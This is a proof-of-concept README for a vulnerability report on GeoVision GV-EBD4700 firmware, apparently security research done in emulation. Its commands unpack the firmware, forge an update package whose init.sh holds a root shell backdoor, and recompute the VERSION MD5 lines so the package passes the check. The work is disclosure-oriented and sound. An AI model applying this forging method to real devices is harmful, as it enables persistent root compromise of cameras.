# B04-10 PoC — GeoVision GV-EBD4700 (A02-GV-EBD4700 V1.11)

Everything below runs on the analysis server, is local (no device, no network target) and
only reads the firmware sample. Scratch goes to `_work/` in the report directory (delete it
when done; the CVE report's `emulation_evidence/` and `image/` keep the captured output).

```
FW=/home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_04/geovision/A02-GV-EBD4700_V1.11_2026_10_13.zip
PY=~/.conda/envs/iotverify/bin/python           # has ubireader, lzallright, pygments
export PATH=$HOME/.local/go/bin:$PYBIN:$PATH    # ubireader_extract_files
export LC_ALL=C

# 1. unpack (zip -> uImage/kernel initramfs + UBI/UBIFS "program" volume -> _work/unp/rootfs)
$PY -I poc/unpack.py $FW _work/unp

# 2. forge: uImage header renamed, program.bin with a root shell backdoor in /program/bin/init.sh,
#    VERSION MD5 lines recomputed (recompute) or left as shipped (stale = negative control)
$PY -I poc/forge_package.py _work/unp/package _work/unp/rootfs _work/medium_pos recompute
$PY -I poc/forge_package.py _work/unp/package _work/unp/rootfs _work/medium_neg stale
$PY -I poc/forge_program_bin.py _work/unp/package/program.bin _work/unp/rootfs/program/bin/init.sh \
    _work/forge/program.bin --check

# 3. full-system emulation: vendor initramfs + vendor /program volume on the Debian 6.1 armmp kernel,
#    one RAM NAND (nandsim) as flash stand-in, vendor rcS runs lab/S41lab -> vendor update_usb / update_move
mkdir -p _work/mods && cd _work/mods && ar x <linux-image-6.1.0-50-armmp_6.1.176-1_armhf.deb> && \
    tar -xJf data.tar.xz ./lib/modules/6.1.0-50-armmp/kernel/drivers/mtd/nand/raw/nandsim.ko && \
    mv lib/modules/6.1.0-50-armmp/kernel/drivers/mtd/nand/raw/nandsim.ko . && cd ../..
$PY -I poc/emu/run_vm.py --rootfs _work/unp/rootfs --vendor-cpio _work/unp/vendor.cpio \
    --mods _work/mods --medium _work/medium_pos --out _work/run_pos --timeout 420
$PY -I poc/emu/run_vm.py --rootfs _work/unp/rootfs --vendor-cpio _work/unp/vendor.cpio \
    --mods _work/mods --medium _work/medium_neg --out _work/run_neg --timeout 420
#    serial console of every run: _work/run_pos/console.log, _work/run_neg/console.log

# 4. host-side check of the forged rootfs volume
ubireader_extract_files -o _work/ubifs_check/forged _work/forge/program.bin
sed -n 19p _work/ubifs_check/forged/*/program/bin/init.sh
```

Files

| file | purpose |
|---|---|
| `unpack.py` | zip / uImage / kernel-embedded initramfs / UBI-UBIFS extraction (python stdlib + ubireader) |
| `forge_program_bin.py` | rewrites UBIFS data node 0 of `/program/bin/init.sh` in place (LZO1X-999, same stream length, node CRC recomputed) |
| `forge_package.py` | builds the attacker medium (`*usb.bin`, `HCM_uimage.bin`, `HCM_program.bin`) and a store-mode zip (`webpkg/`) with VERSION MD5 lines recomputed or stale |
| `emu/build_vm.py` | initramfs builder: vendor cpio + vendor `/program` + `/mnt` medium + `/lab` + `/etc/init.d/S41lab` |
| `emu/run_vm.py` | boots `qemu-system-arm -M virt` with the Debian `vmlinuz-6.1.0-50-armmp`, stops the VM at the end marker or timeout |
| `emu/lab/early`, `emu/lab/S41lab` | guest scripts: `early` is `rdinit`, `S41lab` is run by the vendor `rcS` |
| `make_shots.py` | renders the report screenshots from the real files/logs |
